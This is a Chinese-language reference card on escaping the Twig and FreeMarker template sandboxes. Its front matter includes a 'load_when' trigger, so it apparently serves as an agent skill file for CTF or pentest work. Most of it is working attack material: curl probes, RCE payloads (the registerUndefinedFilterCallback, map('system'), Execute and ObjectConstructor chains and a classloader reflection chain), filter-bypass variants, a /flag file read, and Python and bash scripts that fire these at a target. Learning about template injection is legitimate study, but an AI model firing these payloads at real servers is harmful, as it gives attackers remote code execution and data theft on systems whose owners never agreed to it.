---
title: Twig 与 FreeMarker 沙箱逃逸
categories: ["web"]
topics: ["Twig SSTI", "FreeMarker SSTI", "沙箱逃逸", "Java 模板注入"]
signals: ["twig", "freemarker", "registerUndefinedFilterCallback", "_self", "ObjectConstructor", "Execute"]
load_when: 模板注入目标为 PHP/Twig 或 Java/FreeMarker 环境，需要构造沙箱内 RCE 链时加载
---

# Twig 与 FreeMarker 沙箱逃逸

> **适用版本**：Twig 1.x–3.x（PHP 7.4–8.3）、FreeMarker 2.3.26–2.3.33（Java 8–17）、Spring Boot 2.x–3.x
> **最后更新**：2026-12-06
> **覆盖**：Twig 版本差异、`_self`/`env`/`registerUndefinedFilterCallback`、FreeMarker `Execute`/`API` 内置对象、沙箱类解析限制与被禁用的 `ObjectConstructor`、payload 构造与失败排查
> **参考**：Twig 官方文档、FreeMarker 官方手册、PortSwigger SSTI 研究

**目录**
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

**第一信号**：`{{7*'7'}}` 返回 `49`（Twig 不做字符串重复）；或 Java 栈里出现 `freemarker.template.TemplateException`、`FreeMarker template error`。

**5 分钟命令清单**

```bash
# 1) 引擎判定
curl -s "http://t/?name={{7*7}}"          # 49 → 模板引擎
curl -s "http://t/?name={{7*'7'}}"        # 49 → Twig；7777777 → Jinja2
curl -s "http://t/?name=${7*7}"           # 49 → FreeMarker / JSP EL

# 2) Twig 专项探针
curl -s -G --data-urlencode "name={{_self}}" "http://t/"
curl -s -G --data-urlencode "name={{['id']|map('system')|join}}" "http://t/"
curl -s -G --data-urlencode "name={{'id'|filter('system')}}" "http://t/"

# 3) FreeMarker 专项探针
curl -s -G --data-urlencode 'name=${7*7}' "http://t/"
curl -s -G --data-urlencode 'name=<#assign x="freemarker.template.utility.Execute"?new()>${x("id")}' "http://t/"
curl -s -G --data-urlencode 'name=${"freemarker.template.utility.Execute"?new()("id")}' "http://t/"

# 4) 判断沙箱类
curl -s -G --data-urlencode 'name=${.version}' "http://t/"   # 泄露 FreeMarker 版本
```

| 现象 | 推断 |
| --- | --- |
| `{{7*'7'}}` → `49` | Twig，按 Twig 路径 |
| `${7*7}` → `49`，且报错含 `freemarker` | FreeMarker，按 FreeMarker 路径 |
| `${7*7}` → `49`，报错含 `javax.el` | JSP EL / SpEL，不属本文 |
| Twig 下 `_self` 可用 | 未启用 `SandboxExtension`，可直接 RCE |
| Twig 下 `{{['id']|map('system')}}` 报 `Unknown "system" filter` | 沙箱生效，走 `registerUndefinedFilterCallback` 链 |
| FreeMarker 报 `class freemarker.template.utility.Execute not found` | 版本 ≥2.3.30 或 `newBuiltinClassResolver` 限制 |
| FreeMarker 报 `?new() is not allowed` | `ObjectConstructor` 被移除，走 `api` 或 `static` 路径 |

## 核心知识点

### Twig 版本差异与可利用面

- **Twig 1.x**：`{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}` 是经典链。`_self` 指向模板自身，`env` 暴露 `Twig_Environment`，通过注册未定义过滤器回调把任意 PHP 函数变成过滤器。
- **Twig 2.x**：`_self` 语义变化，`env` 仍可达但需 `{{_self.env}}`；`registerUndefinedFilterCallback` 仍存在。
- **Twig 3.x**：`_self` 指向 `Twig\Template` 实例，`env` 属性仍可能可达；但 `registerUndefinedFilterCallback` 在 2.9+/3.x 被标为内部 API，部分版本不可用（**需实测**）。

通用判断：先打 `{{_self}}`，能打印出对象即说明模板自身被暴露，通常意味着沙箱未完全生效。

### Twig 沙箱（SandboxExtension）

`SandboxExtension` 通过 `checkSecurity` 限制可用标签、过滤器、函数与**属性访问**（`Twig\Sandbox\SecurityPolicy` 的 `allowedProperties`/`allowedMethods` 白名单）。要点：

- 默认白名单很小，`system`/`exec` 不在其中。
- `|map`、`|filter`、`|reduce` 在沙箱中可能仍可用，但回调函数受过滤器白名单约束。
- 关键绕过：**若应用自定义了 `SecurityPolicy` 且白名单过宽**，`{{['id']|map('system')|join}}` 直接可用。
- `{{_self.env}}` 若可达，说明属性访问策略未限制 `env`，可进一步拿 `registerUndefinedFilterCallback`。

### Twig 中的其他 RCE 面

```twig
{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}
{{['id']|map('system')|join}}
{{['id']|filter('system')}}
{{"<?php system('id'); ?>"|map('assert')}}     {{-- 需 zend.assertions 开启 --}}
{{app.request.server.get('PATH')}}             {{-- Symfony 上下文泄露 --}}
```

`{{app}}` 是 Symfony 注入的全局变量，能读到 `request`、`session`，可用于泄露 `APP_SECRET` 进而伪造 session。

### FreeMarker `Execute` 与 `?new()` 机制

FreeMarker 的 `?new()` 内置函数可实例化实现了 `TemplateModel` 的类。`freemarker.template.utility.Execute` 与 `ObjectConstructor` 是历史 RCE 入口：

```freemarker
<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}
${"freemarker.template.utility.Execute"?new()("id")}
<#assign oc="freemarker.template.utility.ObjectConstructor"?new()>
<#assign br=oc("java.io.BufferedReader", oc("java.io.FileReader","/flag"))>
${br.readLine()}
```

自 **FreeMarker 2.3.30** 起，`?new()` 默认使用 `DefaultObjectWrapper`/`newBuiltinClassResolver` 的类解析器，禁止实例化非 `TemplateModel` 的任意类；2.3.34 进一步修复 `ObjectConstructor` 相关 CVE。判定版本用 `${.version}`。

### FreeMarker `api` 与 `static` 内置对象

当 `?new()` 被限制时，FreeMarker 仍提供 `TemplateModel` 层的逃逸：

```freemarker
${"freemarker.template.utility.Execute"?api("id")}          {{-- 非标准调用形式，视配置 --}}
${"freemarker.template.utility.Execute"?new()("id")}
```

更可靠的是 Java 侧 `BeansWrapper` 暴露：

```freemarker
<#assign classloader=object?api.class.protectionDomain.classLoader>
<#assign clazz=classloader.loadClass("java.lang.Runtime")>
${clazz.getMethod("getRuntime").invoke(null).exec("id")}
```

该链要求 `?api` 可用（`BeansWrapper` 未禁用 `api_builtin_enabled`），且目标对象非 null。`object` 可用 `${.data_model}` 或任意已有变量替代。

### 沙箱类解析限制与被禁项

| 版本/配置 | `?new()` | `ObjectConstructor` | `?api` |
| --- | --- | --- | --- |
| FreeMarker < 2.3.30 | 允许任意类 | 可用 | 默认关闭 |
| FreeMarker ≥ 2.3.30 | 仅 `TemplateModel` | 受限 | 默认关闭 |
| Spring Boot `freemarker.template_exception_handler` 默认 | 同上 | 同上 | 同上 |
| 启用 `api_builtin_enabled=true` | 可走 `api` | — | 可用 |

Spring Boot 默认不使用 `freemarker.template.utility.ObjectConstructor`，也不开 `api`；但 `Execute` 若仍被 `newBuiltinClassResolver` 放行（老版本或未配置），则可直接 RCE。

### 两条链的定位方法

- Twig：先确认 `{{_self}}`/`{{_self.env}}` 是否可达 → 再试 `|map`/`|filter` 回调 → 最后才用 `registerUndefinedFilterCallback`。
- FreeMarker：先 `${.version}` 定版本 → `<2.3.30` 直接 `Execute` → 否则试 `?api` → 再看业务是否自定义了 `Configuration` 放开类解析。

## 攻击链与解题流程

### Step 1
**目的**：区分 Twig / FreeMarker / 其他。
**命令**：
```bash
curl -s "http://t/?name={{7*'7'}}"                    # 49 → Twig
curl -s -G --data-urlencode 'name=${7*7}' "http://t/"  # 49 → FreeMarker/EL
```
**前提**：存在被模板求值的参数。
**失败分支**：都返回原文 → 参数未进模板；`${7*7}` 报 JSP 错误 → 走 SpEL/EL 专题。

### Step 2
**目的**：Twig 下确认是否启用沙箱。
**命令**：
```bash
curl -s -G --data-urlencode "name={{_self}}" "http://t/"
curl -s -G --data-urlencode "name={{_self.env}}" "http://t/"
```
**前提**：Step 1 判定为 Twig。
**失败分支**：`SecurityError: Key "env" is not allowed` → 沙箱生效，转 Step 4 的过滤器白名单路径。

### Step 3
**目的**：Twig 直接 RCE。
**命令**：
```bash
curl -s -G --data-urlencode 'name={{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}' "http://t/"
curl -s -G --data-urlencode "name={{['id']|map('system')|join}}" "http://t/"
```
**前提**：`env` 可达或沙箱白名单很宽。
**失败分支**：`Unknown filter` → 试 `|filter('system')`、`|reduce('system')`；全失败则该版本 `registerUndefinedFilterCallback` 已移除，考虑 Symfony `app` 泄露 secret 走 session。

### Step 4
**目的**：FreeMarker 定版本并选链。
**命令**：
```bash
curl -s -G --data-urlencode 'name=${.version}' "http://t/"
curl -s -G --data-urlencode 'name=<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}' "http://t/"
```
**前提**：Step 1 判定为 FreeMarker。
**失败分支**：`?new() is not allowed` → 版本 ≥2.3.30，转 Step 5。

### Step 5
**目的**：FreeMarker 走 `?api` / classloader 链。
**命令**：
```bash
curl -s -G --data-urlencode 'name=<#assign c= "freemarker.template.utility.ObjectConstructor"?new()>${c("java.lang.Runtime")}' "http://t/"
curl -s -G --data-urlencode 'name=<#assign cl=object?api.class.protectionDomain.classLoader>${cl.loadClass("java.lang.Runtime").getMethod("getRuntime").invoke(null).exec("id")}' "http://t/"
```
**前提**：`api_builtin_enabled` 开启或业务自定义 `BeansWrapper`。
**失败分支**：`?api is not available` → 该配置关闭 api，只剩 `Execute` 与业务自定义类；检查是否有 `spring freemarker` 的 `TemplateLoader` 可控路径。

## 常见变体与绕过

- **Twig 关键字过滤**：`{{'s'~'ystem'}}`、`{{['i','d']|join('')}}`、用 `|map` 的数组回调。
- **Twig `{{` 被禁**：`{% set x = ... %}` 语句块、`{% if %}` 内执行。
- **Twig 沙箱白名单**：留意 `allowedTags` 是否含 `apply`（Twig 3 的 `{% apply %}` 可调用过滤器）。
- **FreeMarker 尖括号被转义**：用 `${...}` 直接表达式，避免 `<#assign>`；`Execute` 可内联 `${"freemarker.template.utility.Execute"?new()("id")}`。
- **FreeMarker `?new` 被禁**：`${"java.lang.Runtime"?api}`、`${Runtime?api.getRuntime()}`（需 `api`）。
- **FreeMarker 过滤 `Execute`**：`?api` + `getConstructor` 反射、或 `Class.forName` 字符串拼接。
- **Spring 环境**：`${T(java.lang.Runtime).getRuntime().exec("id")}` 属于 SpEL 而非 FreeMarker，模板引擎判定错误会导致 payload 全废。
- **Freemarker `<#assign>` 被限制**：用 `#list`/`#if` 的副作用、或在 `?new()` 后直接调用。
- **Twig 2.9+ 内部 API 移除**：`registerUndefinedFilterCallback` 报 private → 改用 `{{['cmd']|map('passthru')}}`（若可用）。

## 工具与脚本模板

### 依赖与版本

| 工具 | 版本 | 用途 |
| --- | --- | --- |
| PHP | 8.1+ + twig/twig 3.x | 本地 Twig 复现 |
| JDK | 17 | 本地 FreeMarker 复现 |
| FreeMarker | 2.3.32 | 对应大多数 Spring Boot 3.x |
| python3 | 3.10+ | payload 生成 |
| requests | 2.31+ | HTTP |

### 模板一：Twig/FreeMarker 双引擎探测脚本

```python
#!/usr/bin/env python3
"""探测目标模板引擎并给出候选 payload。"""
from urllib.parse import quote
import requests, sys

URL, PARAM = "http://target/", "name"
PROBES = {
    "jinja_twig": "{{7*'7'}}",
    "freemarker": "${7*7}",
    "twig_self": "{{_self}}",
    "twig_env": "{{_self.env}}",
    "fm_version": "${.version}",
}

def probe(payload: str, method: str = "GET") -> str:
    if method == "GET":
        r = requests.get(URL, params={PARAM: payload}, timeout=10)
    else:
        r = requests.post(URL, data={PARAM: payload}, timeout=10)
    return r.text

if __name__ == "__main__":
    for name, p in PROBES.items():
        body = probe(p)
        hit = "49" in body or "Twig" in body or "freemarker" in body or "Template" in body
        print(f"[{'HIT' if hit else '...'}] {name:<14} {p}")
        if hit:
            print("    ", body[:180].replace("\n", " "))
```

### 模板二：FreeMarker 版本分支 payload

```bash
#!/usr/bin/env bash
# 用法: ./fm.sh http://target/ name
TARGET="${1:-http://target/}"; P="${2:-name}"
probe() { curl -s -G --data-urlencode "$P=$1" "$TARGET"; }

echo "[*] version: $(probe '${.version}')"
echo "[*] Execute: $(probe '<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}')"
echo "[*] ObjectConstructor: $(probe '<#assign oc="freemarker.template.utility.ObjectConstructor"?new()>${oc("java.lang.Runtime")}')"
echo "[*] api: $(probe '<#assign cl=object?api.class.protectionDomain.classLoader>${cl.loadClass("java.lang.Runtime").getMethod("getRuntime").invoke(null).exec("id")}')"
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 用 Jinja2 payload 打 Twig | `{{''.__class__}}` 报语法错 | 先跑 `{{7*'7'}}` 判定引擎 |
| 把 SpEL 当 FreeMarker | `${T(java.lang.Runtime)}` 报 FreeMarker 语法错 | 看报错包名 |
| 版本盲区 | `?new()` 报 not allowed | `${.version}` 打印版本 |
| 认为 `_self` 一定可用 | `{{_self}}` 输出空或报错 | Twig 3 中 `_self` 语义已变，试 `{{_self.env}}` |
| 忽略 Spring 的 `freemarker` 配置 | `Execute` 被禁 | 检查是否自定义 `Configuration`/`newBuiltinClassResolver` |
| payload 含 `<#` 被 HTML 转义 | 页面无反应 | 改 `${...}` 内联形式 |
| `|map('system')` 报未知过滤器 | 沙箱白名单不含 system | 换 `passthru`/`shell_exec`/`exec` 逐个试 |

## 进阶方向

- 研究 Twig 3.x `{% apply %}` 标签在沙箱中的过滤器解析路径，是否存在未走 `SecurityPolicy` 的旁路。
- 关注 FreeMarker 2.3.34+ 对 `ObjectConstructor` 的封禁细节，验证 `?api` 的默认状态。
- 探索 Spring Boot 3 自动配置下 `freemarker.template.Configuration` 的默认类解析器。
- 研究 Twig 与 Symfony Profiler/`app` 全局变量结合的 secret 泄露链，走 session 伪造而非 RCE。
- 关注 Java 17 强封装对 `?api` 反射链的影响（`--add-opens` 场景）。

## 参考来源

1. Twig Documentation (extends/sandbox) — https://twig.symfony.com/doc/3.x/tags/extends.html （访问于 2026-12-06）
2. Twig Sandbox Extension — https://twig.symfony.com/doc/3.x/api.html#sandbox-extension （访问于 2026-12-06）
3. FreeMarker Manual: `?new` built-in — https://freemarker.apache.org/docs/ref_builtins_expert.html （访问于 2026-12-06）
4. FreeMarker Manual: Security — https://freemarker.apache.org/docs/app_secure.html （访问于 2026-12-06）
5. FreeMarker Changelog (2.3.30–2.3.34) — https://freemarker.apache.org/docs/app_versions.html （访问于 2026-12-06）
6. PortSwigger: Server-side template injection — https://portswigger.net/web-security/server-side-template-injection （访问于 2026-12-06）
7. HackTricks: SSTI (Twig/FreeMarker) — https://book.hacktricks.xyz/pentesting-web/ssti-server-side-template-injection （访问于 2026-12-06）
8. OWASP: Server-Side Template Injection — https://owasp.org/www-community/attacks/Server-Side_Template_Injection （访问于 2026-12-06）
9. CVE-2021-25770 FreeMarker 相关公告 — https://nvd.nist.gov/vuln/detail/CVE-2021-25770 （访问于 2026-12-06）
